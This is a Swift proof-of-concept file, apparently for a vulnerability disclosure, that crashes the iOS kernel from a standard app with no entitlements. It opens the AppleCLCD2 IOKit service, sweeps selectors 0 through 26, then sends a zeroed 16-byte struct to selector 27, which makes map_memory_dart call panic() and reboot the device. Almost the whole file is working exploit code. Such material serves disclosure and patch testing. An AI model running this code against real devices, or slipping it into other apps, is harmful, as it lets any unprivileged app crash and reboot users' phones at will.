// poc_clcd2_panic.swift
// AppleCLCD2 unprivileged kernel panic — PoC
// CVE: pending Apple assignment
// Affected: iOS 27.0.1 (24A446) · 27.2 (24B119, static) · 27.3 (24C5037i, static)
// Requires: no entitlements, uid 501 (standard app container)
//
// Root cause: map_memory_dart() (DCPUtils.cpp:57) unconditionally calls
// panic() when IODMACommand::genIOVMSegments() fails. A zeroed struct
// supplies a null DMA address, which always fails genIOVMSegments.

import Foundation
import IOKit

// C function-like macros aren't bridged automatically; define the values directly.
// kIOReturnNotFound = iokit_common_err(0x2f0) = 0xe00002f0
let kPocNotFound = IOReturn(bitPattern: 0xe00002f0)
// mach_task_self() is a macro over the global mach_task_self_
let kPocTaskSelf: mach_port_t = mach_task_self_

/// Opens AppleCLCD2 and sends a zeroed struct to selector 27.
/// The kernel panics inside map_memory_dart before this function returns.
/// Returns only if the service is not present (simulator, unsupported SoC).
@discardableResult
func triggerCLCD2Panic() -> IOReturn {

    // 1. Find the AppleCLCD2 service (available to any app, uid 501)
    let matching = IOServiceMatching("AppleCLCD2")
    let service  = IOServiceGetMatchingService(kIOMainPortDefault, matching)
    guard service != 0 else {
        print("[poc] AppleCLCD2 not found — not on a supported device")
        return kPocNotFound
    }
    defer { IOObjectRelease(service) }

    // 2. Open user client, type 0 — succeeds with no entitlements (kr=0 confirmed [O])
    var conn: io_connect_t = 0
    var kr = IOServiceOpen(service, kPocTaskSelf, 0, &conn)
    guard kr == kIOReturnSuccess else {
        print(String(format: "[poc] IOServiceOpen failed: 0x%08x", kr))
        return kr
    }
    defer { IOServiceClose(conn) }

    // 3. Warm up by sweeping sel 0..26 (observed in every confirmed panic;
    //    each call returns BadArgument. Static analysis shows no dependency
    //    on these calls — kept to match the confirmed configuration).
    var warmInput = [UInt8](repeating: 0, count: 16)
    var warmOutScalar: UInt64 = 0
    var warmOutCount: UInt32 = 1
    for sel in UInt32(0)..<27 {
        // ignore return values — these are state-warming calls
        IOConnectCallMethod(conn, sel,
                            nil, 0,
                            &warmInput, warmInput.count,
                            &warmOutScalar, &warmOutCount,
                            nil, nil)
    }

    // 4. Trigger: sel 27, zeroed 16-byte struct {u64 address=0, u32 length=0},
    //    1 scalar out.  → IOMFB::MemDescRelay::withAddressRange(0, 0) →
    //    IODMACommand::genIOVMSegments returns 0xe00002e8 → DCPUtils.cpp:57 panic()
    var input = [UInt8](repeating: 0, count: 16)
    var outScalar: UInt64 = 0
    var outScalarCount: UInt32 = 1

    print("[poc] firing selector 27 (sis=16, so=1) — device will reboot now")

    // ← kernel panics here; the remaining lines are never reached
    kr = IOConnectCallMethod(conn, 27,
                             nil, 0,
                             &input, input.count,
                             &outScalar, &outScalarCount,
                             nil, nil)

    print(String(format: "[poc] returned 0x%08x (should not reach here)", UInt32(bitPattern: kr)))
    return kr
}

// Uncomment to trigger from a command-line build:
// triggerCLCD2Panic()
